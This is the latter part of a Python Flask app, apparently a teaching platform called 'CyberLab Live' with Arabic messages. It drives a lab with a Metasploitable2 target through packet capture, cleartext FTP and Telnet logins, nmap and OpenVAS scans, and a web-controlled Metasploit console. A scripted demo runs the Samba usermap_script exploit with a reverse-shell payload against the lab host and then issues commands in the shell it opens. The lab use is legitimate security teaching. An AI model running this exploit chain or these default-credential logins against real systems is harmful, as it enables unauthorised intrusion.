        return jsonify({
            "running": CAP.running,
            "iface": CAP.iface,
            "pcap": CAP.pcap.name if CAP.pcap else None,
            "pcap_url": f"/api/pcap/{CAP.pcap.name}" if CAP.pcap else None,
            "elapsed": round(time.time() - CAP.started, 1) if CAP.running and CAP.started else 0,
            "total": total,
            "since": since_i,
            "rows": rows,
            "analysis": CAP.analysis if not CAP.running else None,
        })


@app.get("/api/pcap/<path:name>")
def api_pcap_file(name: str):
    return send_from_directory(RUNS / "pcap", name, as_attachment=False)


@app.get("/api/capture/history")
def api_capture_history():
    files = sorted((RUNS / "pcap").glob("*.pcap"), key=lambda p: p.stat().st_mtime, reverse=True)[:8]
    return jsonify({
        "live": [{
            "name": f.name, "size": f.stat().st_size,
            "mtime": _dt.datetime.fromtimestamp(f.stat().st_mtime).strftime("%H:%M:%S"),
            "url": f"/api/pcap/{f.name}",
        } for f in files],
        "original": {"name": "lab_traffic.pcap", "size": (ROOT / "pcap" / "lab_traffic.pcap").stat().st_size if (ROOT / "pcap" / "lab_traffic.pcap").exists() else 0,
                     "url": "/files/pcap/lab_traffic.pcap"},
    })


def _resolve_pcap(data: dict) -> Optional[pathlib.Path]:
    name = data.get("file")
    if name:
        p = (RUNS / "pcap" / os.path.basename(name)).resolve()
        if str(p).startswith(str((RUNS / "pcap").resolve())) and p.exists():
            return p
    with CAP.lock:
        return CAP.pcap if CAP.pcap and CAP.pcap.exists() else None


@app.post("/api/capture/follow")
def api_capture_follow():
    data = request.get_json(silent=True) or {}
    pcap = _resolve_pcap(data)
    if not pcap:
        return jsonify(ok=False, error="لا يوجد ملف PCAP محفوظ بعد"), 400
    try:
        stream = int(data.get("stream", 0))
    except (ValueError, TypeError):
        return jsonify(ok=False, error="رقم stream غير صالح"), 400
    if not (0 <= stream <= 5000):
        return jsonify(ok=False, error="رقم stream خارج المدى"), 400
    p = run_cmd(["tshark", "-r", str(pcap), "-q", "-z", f"follow,tcp,ascii,{stream}"], timeout=20)
    text = p.stdout or p.stderr or ""
    if p.returncode != 0 and not text.strip():
        text = "تعذر استخراج المحادثة"
    return jsonify(ok=True, stream=stream, text=text[:30000], file=pcap.name)


@app.post("/api/capture/filter")
def api_capture_filter():
    data = request.get_json(silent=True) or {}
    pcap = _resolve_pcap(data)
    if not pcap:
        return jsonify(ok=False, error="لا يوجد ملف PCAP محفوظ بعد"), 400
    flt = (data.get("filter") or "").strip()
    if len(flt) > 300:
        return jsonify(ok=False, error="فلتر طويل جدًا"), 400
    rows, err = _tshark_fields(
        pcap, flt or None,
        ["frame.number", "frame.time_relative", "ip.src", "ip.dst",
         "_ws.col.Protocol", "frame.len", "_ws.col.Info"], separator="|")
    if err:
        return jsonify(ok=False, error=err), 400
    out = []
    for r in rows[:300]:
        if len(r) < 7:
            continue
        out.append({"no": r[0], "time": r[1], "src": r[2], "dst": r[3],
                    "proto": r[4], "len": r[5], "info": "|".join(r[6:])})
    return jsonify(ok=True, total=len(rows), rows=out, file=pcap.name)


# --------------------------------------------------------------------------
# Real traffic generators (shows cleartext protocols live)
# --------------------------------------------------------------------------
@app.post("/api/traffic/ftp")
def api_traffic_ftp():
    ensure_ms2()
    logs = []
    try:
        f = ftplib.FTP()
        f.connect(TARGET, 21, timeout=5)
        logs.append("220 banner received")
        msg = f.login("msfadmin", "msfadmin")
        logs.append(f"USER msfadmin / PASS msfadmin -> {msg}")
        lines = []
        f.retrlines("LIST", lines.append)
        logs.append("LIST -> " + " | ".join(lines[:3]))
        f.quit()
        return jsonify(ok=True, message="تم إرسال جلسة FTP حقيقية (بيانات الدخول بنص صريح)", log="\n".join(logs))
    except Exception as e:  # noqa: BLE001
        return jsonify(ok=False, error=str(e)), 500


@app.post("/api/traffic/telnet")
def api_traffic_telnet():
    ensure_ms2()
    try:
        s = socket.create_connection((TARGET, 23), timeout=5)
        s.settimeout(0.6)
        chunks = []

        def _read():
            try:
                while True:
                    d = s.recv(2048)
                    if not d:
                        break
                    chunks.append(d)
            except socket.timeout:
                pass

        time.sleep(0.25)
        _read()
        s.sendall(b"msfadmin\r\n")
        time.sleep(0.35)
        _read()
        s.sendall(b"msfadmin\r\n")
        time.sleep(0.45)
        _read()
        s.sendall(b"id; uname -a; exit\r\n")
        time.sleep(0.6)
        _read()
        s.close()
        raw = b"".join(chunks)
        txt = _decode_telnet_hex(raw.hex())
        return jsonify(ok=True, message="تم إرسال جلسة Telnet حقيقية (اسم المستخدم وكلمة المرور بنص صريح)", log=txt[-600:])
    except Exception as e:  # noqa: BLE001
        return jsonify(ok=False, error=str(e)), 500


@app.post("/api/traffic/http")
def api_traffic_http():
    ensure_ms2()
    results = []
    try:
        for path in ("/", "/mutillidae/"):
            req = urllib.request.Request(f"http://{TARGET}{path}",
                                         headers={"User-Agent": "curl/8.22.0"})
            with urllib.request.urlopen(req, timeout=5) as r:
                body = r.read()
                results.append({"path": path, "status": r.status, "bytes": len(body)})
        return jsonify(ok=True, message="تم إرسال طلبات HTTP حقيقية إلى المنفذ 80", results=results)
    except Exception as e:  # noqa: BLE001
        return jsonify(ok=False, error=str(e)), 500


@app.post("/api/traffic/scan")
def api_traffic_scan():
    ensure_ms2()
    p = run_cmd(["nmap", "-sS", "--top-ports", "20", "-T4", TARGET], timeout=45)
    tail = "\n".join((p.stdout or "").splitlines()[-12:])
    return jsonify(ok=p.returncode in (0, 1), log=tail)


@app.post("/api/wireshark/gui")
def api_wireshark_gui():
    ensure_ms2()
    iface = bridge_iface()
    if not iface:
        return jsonify(ok=False, error="واجهة الجسر غير موجودة"), 400
    if not os.path.exists("/usr/bin/wireshark"):
        return jsonify(ok=False, error="Wireshark غير مثبت"), 400
    try:
        subprocess.Popen(
            ["/usr/sbin/runuser", "-u", "kali", "--", "env", "DISPLAY=:0.0",
             "XAUTHORITY=/home/kali/.Xauthority", "/usr/bin/wireshark", "-i", iface, "-k"],
            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, stdin=subprocess.DEVNULL,
            start_new_session=True,
        )
        return jsonify(ok=True, message=f"تم فتح Wireshark الرسومي على {iface}")
    except Exception as e:  # noqa: BLE001
        return jsonify(ok=False, error=str(e)), 500


# --------------------------------------------------------------------------
# OpenVAS / GVM live endpoints
# --------------------------------------------------------------------------
@app.get("/api/openvas/status")
def api_openvas_status():
    tasks, err = fetch_tasks(force=False)
    services = {s: svc_active(s) for s in GVM_SERVICES}
    return jsonify({
        "ok": err is None and os.path.exists(GVM_SOCK),
        "error": err,
        "services": services,
        "socket": os.path.exists(GVM_SOCK),
        "tasks": tasks,
        "primary": pick_primary(tasks),
        "demo": pick_demo(tasks),
    })


@app.get("/api/openvas/results")
def api_openvas_results():
    tasks, err = fetch_tasks(force=True)
    if err:
        return jsonify(ok=False, error=err), 503
    primary = pick_primary(tasks)
    if not primary or not primary.get("last_report"):
        return jsonify(ok=False, error="لا يوجد تقرير مكتمل"), 404
    try:
        data = fetch_report_results(primary["last_report"]["id"], force=request.args.get("force") == "1")
    except Exception as e:  # noqa: BLE001
        return jsonify(ok=False, error=str(e)), 500
    data["ok"] = True
    data["task"] = primary
    return jsonify(data)


@app.post("/api/openvas/scan/start")
def api_openvas_scan_start():
    if not os.path.exists(GVM_SOCK) or not svc_active("gvmd"):
        return jsonify(ok=False, error="خدمات GVM غير جاهزة — اضغط تحديث أو أعد المحاولة"), 503
    tasks, err = fetch_tasks(force=True)
    if err:
        return jsonify(ok=False, error=err), 503
    demo = pick_demo(tasks)
    if demo and demo["status"] in ("Running", "Queued", "Requested"):
        return jsonify(ok=True, task=demo, message="الفحص المباشر قيد التشغيل بالفعل")
    if demo:
        task_id = demo["id"]
    else:
        xml = (f'<create_task><name>{GVM_DEMO_NAME}</name>'
               f'<comment>Live demo scan launched from CyberLab Live platform</comment>'
               f'<config id="{GVM_CONFIG_ID}"/><target id="{GVM_TARGET_ID}"/>'
               f'<scanner id="{GVM_SCANNER_ID}"/></create_task>')
        out, err = gmp(xml, timeout=25)
        m = re.search(r'<create_task_response[^>]*status="(\d+)"[^>]*id="([0-9a-f-]+)"', out)
        if not m:
            m2 = re.search(r'id="([0-9a-f-]+)"[^>]*status="(\d+)"', out)
            if not m2:
                return jsonify(ok=False, error=f"فشل إنشاء مهمة جديدة: {(out or err)[:220]}"), 500
            task_id = m2.group(1)
        else:
            task_id = m.group(2)
    out, err = gmp(f'<start_task task_id="{task_id}"/>', timeout=25)
    if 'status="202"' not in out and 'status="200"' not in out:
        return jsonify(ok=False, error=f"فشل بدء الفحص: {(out or err)[:220]}"), 500
    time.sleep(1.0)
    tasks, _ = fetch_tasks(force=True)
    return jsonify(ok=True, task_id=task_id, task=pick_demo(tasks), message="تم إرسال الفحص الحقيقي إلى GVM")


@app.post("/api/openvas/scan/stop")
def api_openvas_scan_stop():
    tasks, err = fetch_tasks(force=True)
    if err:
        return jsonify(ok=False, error=err), 503
    demo = pick_demo(tasks)
    if not demo:
        return jsonify(ok=False, error="لا توجد مهمة فحص مباشر بعد"), 404
    out, err = gmp(f'<stop_task task_id="{demo["id"]}"/>', timeout=20)
    # GVM can answer 400 ("Internal error stopping task") when the task is
    # already in a stopping/stopped state even though the stop took effect.
    # Trust the authoritative task state after a short refresh.
    for _ in range(10):
        time.sleep(0.4)
        tasks, _ = fetch_tasks(force=True)
        cur = pick_demo(tasks)
        status = (cur or {}).get("status", "")
        if status in ("Stopped", "Done", "Interrupted"):
            return jsonify(ok=True, task=cur, message=f"تم إيقاف الفحص (الحالة: {status})")
        if status in ("Stop Requested", "Stopping"):
            return jsonify(ok=True, task=cur, message="تم إرسال أمر الإيقاف، جارٍ إنهاء الفحص")
    if 'status="200"' in out or 'status="202"' in out:
        return jsonify(ok=True, task=pick_demo(tasks), message="تم إرسال أمر إيقاف الفحص")
    return jsonify(ok=False, error=f"فشل إيقاف الفحص: {(out or err)[:220]}"), 500


# --------------------------------------------------------------------------
# Metasploit interactive PTY session
# --------------------------------------------------------------------------
ANSI_RE = re.compile(
    r"\x1b\[[0-9;?]*[ -/]*[@-~]"
    r"|\x1b\][^\x07]*(?:\x07|\x1b\\)"
    r"|\x1b[()][A-Za-z0-9]"
    r"|\x1b[=>]"
    r"|\x1b\[[0-9;?]*[A-Za-z]"
)


def clean_term(s: str) -> str:
    s = ANSI_RE.sub("", s)
    s = s.replace("\r\n", "\n").replace("\r", "")
    s = "".join(ch for ch in s if ch in "\n\t" or ord(ch) >= 32)
    return s


def _kill_orphan_msf():
    """Reap stale msfconsole PTY children left behind if the server process was
    killed abruptly.  Only processes owned by kali with parent PID 1 are hit."""
    victims = []
    try:
        for entry in os.listdir("/proc"):
            if not entry.isdigit():
                continue
            pid = int(entry)
            try:
                with open(f"/proc/{pid}/cmdline", "rb") as fh:
                    cmd = fh.read().replace(b"\x00", b" ").decode("utf-8", "replace")
                if "msfconsole" not in cmd:
                    continue
                if os.stat(f"/proc/{pid}").st_uid != KALI_UID:
                    continue
                ppid = None
                with open(f"/proc/{pid}/status", "r", encoding="utf-8", errors="replace") as fh:
                    for line in fh:
                        if line.startswith("PPid:"):
                            ppid = int(line.split()[1])
                            break
                if ppid == 1:
                    victims.append(pid)
            except Exception:
                continue
    except Exception:
        return
    for pid in victims:
        try:
            os.kill(pid, signal.SIGTERM)
        except Exception:
            pass
    if victims:
        time.sleep(0.6)
        for pid in victims:
            try:
                os.kill(pid, signal.SIGKILL)
            except Exception:
                pass


class MsfSession:
    def __init__(self):
        self.lock = threading.RLock()
        self.proc: Optional[subprocess.Popen] = None
        self.master: Optional[int] = None
        self.reader: Optional[threading.Thread] = None
        self.buf = ""
        self.epoch = 0
        self.started_at: Optional[float] = None
        self.demo_running = False
        self.log_path: Optional[pathlib.Path] = None

    def running(self) -> bool:
        return bool(self.proc and self.proc.poll() is None)

    def start(self, restart: bool = False):
        with self.lock:
            if not restart and self.running():
                return
            self._stop_locked()
            _kill_orphan_msf()
            self.buf = ""
            self.epoch += 1
            self.started_at = time.time()
            master, slave = pty.openpty()
            try:
                fcntl.ioctl(slave, termios.TIOCSWINSZ, struct.pack("HHHH", 45, 180, 0, 0))
            except Exception:
                pass
            env = os.environ.copy()
            env.update({
                "TERM": "xterm-256color", "HOME": "/home/kali", "USER": "kali",
                "LOGNAME": "kali", "COLUMNS": "180", "LINES": "45", "LANG": "C.UTF-8",
            })
            stamp = time.strftime("%Y%m%d_%H%M%S")
            self.log_path = RUNS / "msf" / f"live_msf_{stamp}.log"
            kwargs: dict[str, Any] = dict(
                stdin=slave, stdout=slave, stderr=slave, cwd=str(ROOT), env=env,
                close_fds=True, start_new_session=True,
            )
            if os.geteuid() == 0:
                kwargs.update(user=KALI_UID, group=KALI_GID)
            try:
                self.proc = subprocess.Popen(["/usr/bin/msfconsole", "-q"], **kwargs)
            except Exception:
                os.close(master)
                os.close(slave)
                raise
            os.close(slave)
            self.master = master
            self.reader = threading.Thread(target=self._reader,
                                           args=(self.proc, master, self.epoch, self.log_path),
                                           daemon=True)
            self.reader.start()

    def _stop_locked(self):
        p, m = self.proc, self.master
        self.proc = None
        self.master = None
        if p and p.poll() is None:
            try:
                os.killpg(os.getpgid(p.pid), signal.SIGTERM)
            except Exception:
                try:
                    p.terminate()
                except Exception:
                    pass
            for _ in range(25):
                if p.poll() is not None:
                    break
                time.sleep(0.1)
            if p.poll() is None:
                try:
                    os.killpg(os.getpgid(p.pid), signal.SIGKILL)
                except Exception:
                    pass
        if m is not None:
            try:
                os.close(m)
            except Exception:
                pass

    def _reader(self, proc, master, epoch, log_path):
        lf = None
        try:
            lf = open(log_path, "a", encoding="utf-8")
        except Exception:
            pass
        try:
            while True:
                try:
                    r, _, _ = select.select([master], [], [], 0.4)
                except Exception:
                    break
                if r:
                    try:
                        data = os.read(master, 8192)
                    except OSError:
                        break
                    if not data:
                        break
                    text = clean_term(data.decode("utf-8", "replace"))
                    if text:
                        with self.lock:
                            if epoch == self.epoch:
                                self.buf += text
                                if len(self.buf) > 700000:
                                    self.buf = self.buf[-500000:]
                        if lf:
                            try:
                                lf.write(text)
                                lf.flush()
                            except Exception:
                                pass
                else:
                    if proc.poll() is not None:
                        break
        finally:
            if lf:
                try:
                    lf.close()
                except Exception:
                    pass

    def send(self, text: str) -> bool:
        text = (text or "").strip("\n")
        if not text.strip():
            return False
        with self.lock:
            if not self.running() or self.master is None:
                return False
            try:
                os.write(self.master, (text + "\n").encode("utf-8"))
                return True
            except OSError:
                return False

    def status(self) -> dict:
        with self.lock:
            buf = self.buf
            running = self.running()
            ready = running and bool(re.search(r"msf[^\n]{0,160}>\s*$", buf[-3000:]))
            if not running:
                state = "off"
            elif self.demo_running:
                state = "demo"
            elif ready:
                state = "ready"
            elif buf:
                state = "session" if "session" in buf[-2000:] and "opened" in buf[-2000:] else "booting"
            else:
                state = "booting"
            return {
                "running": running, "ready": ready, "state": state,
                "demo_running": self.demo_running, "epoch": self.epoch,
                "uptime": round(time.time() - self.started_at, 1) if running and self.started_at else 0,
            }

    def wait_prompt(self, start_idx: int, timeout: float) -> bool:
        rx = re.compile(r"msf[^\n]{0,170}>\s*")
        t0 = time.time()
        while time.time() - t0 < timeout:
            with self.lock:
                chunk = self.buf[start_idx:]
                alive = self.running()
            if rx.search(chunk):
                return True
            if not alive:
                return False
            time.sleep(0.12)
        return False

    def wait_pattern(self, pattern: str, start_idx: int, timeout: float) -> bool:
        rx = re.compile(pattern)
        t0 = time.time()
        while time.time() - t0 < timeout:
            with self.lock:
                chunk = self.buf[start_idx:]
                alive = self.running()
            if rx.search(chunk):
                return True
            if not alive:
                return False
            time.sleep(0.15)
        return False

    def run_demo(self) -> bool:
        with self.lock:
            if self.demo_running:
                return False
            self.demo_running = True
        threading.Thread(target=self._demo_worker, daemon=True).start()
        return True

    def _demo_worker(self):
        try:
            self.start(restart=True)
            # wait for first prompt
            t0 = time.time()
            booted = False
            while time.time() - t0 < 55:
                with self.lock:
                    if re.search(r"msf[^\n]{0,170}>\s*", self.buf):
                        booted = True
                        break
                    alive = self.running()
                if not alive:
                    break
                time.sleep(0.15)
            if not booted:
                return
            time.sleep(0.3)
            cmds = [
                "use exploit/multi/samba/usermap_script",
                "set RHOSTS 172.28.0.10",
                "set LHOST 172.28.0.1",
                "set LPORT 4445",
                "set PAYLOAD cmd/unix/reverse",
            ]
            for c in cmds:
                with self.lock:
                    idx = len(self.buf)
                if not self.send(c):
                    return
                self.wait_prompt(idx, timeout=8.0)
                time.sleep(0.15)
            with self.lock:
                idx = len(self.buf)
            if not self.send("run"):
                return
            ok = self.wait_pattern(r"session \d+ opened", idx, timeout=50)
            if not ok:
                return
            time.sleep(1.0)
            with self.lock:
                tail = self.buf[idx:]
            # if msfconsole returned to its own prompt instead of auto-interacting, enter session 1
            if re.search(r"msf[^\n]{0,170}>\s*$", tail):
                self.send("sessions -i 1")
                time.sleep(0.8)
            self.send("id")
            time.sleep(1.1)
            self.send("hostname")
            time.sleep(0.9)
        finally:
            with self.lock:
                self.demo_running = False


MSF = MsfSession()


@app.get("/api/msf/status")
def api_msf_status():
    return jsonify(MSF.status())


@app.post("/api/msf/start")
def api_msf_start():
    try:
        MSF.start()
        return jsonify(ok=True, message="جارٍ تشغيل msfconsole...")
    except Exception as e:  # noqa: BLE001
        return jsonify(ok=False, error=str(e)), 500


@app.post("/api/msf/restart")
def api_msf_restart():
    try:
        with MSF.lock:
            MSF.demo_running = False
        MSF.start(restart=True)
        return jsonify(ok=True, message="تمت إعادة تشغيل جلسة Metasploit")
    except Exception as e:  # noqa: BLE001
        return jsonify(ok=False, error=str(e)), 500


@app.post("/api/msf/demo")
def api_msf_demo():
    if not MSF.run_demo():
        return jsonify(ok=False, error="السيناريو قيد التشغيل بالفعل"), 409
    return jsonify(ok=True, message="بدأ السيناريو الكامل: استخدام الوحدة ← الإعداد ← الاستغلال ← التحقق")


@app.post("/api/msf/input")
def api_msf_input():
    data = request.get_json(silent=True) or {}
    text = data.get("text", "")
    if not isinstance(text, str) or len(text) > 500:
        return jsonify(ok=False, error="أمر غير صالح"), 400
    if not MSF.running():
        return jsonify(ok=False, error="جلسة msfconsole غير جاهزة بعد"), 409
    if not MSF.send(text):
        return jsonify(ok=False, error="تعذر إرسال الأمر"), 500
    return jsonify(ok=True)


@app.get("/api/msf/stream")
def api_msf_stream():
    def gen():
        epoch = MSF.epoch
        pos = 0
        last_ping = time.time()
        while True:
            with MSF.lock:
                cur_epoch = MSF.epoch
                buf = MSF.buf
            if cur_epoch != epoch:
                epoch = cur_epoch
                pos = 0
                yield "event: reset\ndata: {}\n\n"
                continue
            if pos < len(buf):
                chunk = buf[pos:]
                pos = len(buf)
                yield f"event: data\ndata: {json.dumps(chunk)}\n\n"
                last_ping = time.time()
            elif time.time() - last_ping > 10:
                yield ": ping\n\n"
                last_ping = time.time()
            time.sleep(0.08)

    return Response(gen(), mimetype="text/event-stream",
                    headers={"Cache-Control": "no-cache", "X-Accel-Buffering": "no"})


# --------------------------------------------------------------------------
# Global status + lab ensure + reports files
# --------------------------------------------------------------------------
@app.get("/api/status")
def api_status():
    ports = {p: tcp_open(TARGET, p, 0.2) for p in (21, 22, 23, 80, 139, 445)}
    online = any(ports.values()) or tcp_open(TARGET, 1524, 0.15)
    echo_txt = tcp_open(TARGET, 21, 0.2)
    online = online or echo_txt
    tasks, terr = fetch_tasks(force=False)
    primary = pick_primary(tasks)
    demo = pick_demo(tasks)
    services = {s: svc_active(s) for s in GVM_SERVICES}
    return jsonify({
        "target": {"ip": TARGET, "online": online, "ports": ports},
        "attacker": {"ip": ATTACKER, "iface": bridge_iface()},
        "docker": ms2_running(),
        "gvm": {
            "ok": bool(services.get("gvmd") and services.get("redis-server") and os.path.exists(GVM_SOCK)),
            "services": services, "socket": os.path.exists(GVM_SOCK),
            "primary": primary, "demo": demo, "error": terr,
        },
        "msf": MSF.status(),
        "capture": {
            "running": CAP.running, "iface": CAP.iface,
            "pcap": CAP.pcap.name if CAP.pcap else None,
            "count": len(CAP.rows),
        },
        "time": now_iso(),
    })


@app.post("/api/lab/ensure")
def api_lab_ensure():
    def work():
        ensure_ms2()
        ensure_gvm()
        if not MSF.running():
            try:
                MSF.start()
            except Exception:
                pass
    threading.Thread(target=work, daemon=True).start()
    return jsonify(ok=True, message="جارٍ تجهيز المعمل: تشغيل الهدف وخدمات GVM وجلسة Metasploit...")


@app.get("/files/<path:relpath>")
def serve_project_file(relpath: str):
    relpath = relpath.replace("\\", "/")
    if relpath.startswith("/") or ".." in relpath.split("/"):
        abort(404)
    allowed_top = {"scans", "pcap", "openvas", "logs", "report", "presentation", "evidence", "deliverables"}
    top = relpath.split("/")[0]
    if top not in allowed_top:
        abort(404)
    full = (ROOT / relpath).resolve()
    try:
        full.relative_to(ROOT.resolve())
    except ValueError:
        abort(404)
    if not full.exists() or not full.is_file():
        abort(404)
    return send_from_directory(ROOT, relpath, as_attachment=False)


@app.get("/")
def index():
    return render_template("index.html", case_line=CASE_LINE)


# --------------------------------------------------------------------------
# Startup
# --------------------------------------------------------------------------
def startup_init():
    try:
        ensure_ms2()
    except Exception as e:  # noqa: BLE001
        print("[startup] target:", e, flush=True)
    try:
        ensure_gvm()
    except Exception as e:  # noqa: BLE001
        print("[startup] gvm:", e, flush=True)
    try:
        MSF.start()
    except Exception as e:  # noqa: BLE001
        print("[startup] msf:", e, flush=True)


if __name__ == "__main__":
    HOST = os.environ.get("HOST", "127.0.0.1")
    PORT = int(os.environ.get("PORT", "8080"))
    print("=" * 62, flush=True)
    print("  CyberLab Live — منصة العرض الحيّة", flush=True)
    print(f"  {CASE_LINE}", flush=True)
    print(f"  افتح المتصفح على: http://{'127.0.0.1' if HOST == '0.0.0.0' else HOST}:{PORT}", flush=True)
    print("  الأدوات: Nmap · tshark/Wireshark · OpenVAS (GMP) · Metasploit PTY", flush=True)
    print("=" * 62, flush=True)
    threading.Thread(target=startup_init, daemon=True).start()
    app.run(host=HOST, port=PORT, threaded=True, use_reloader=False, debug=False)
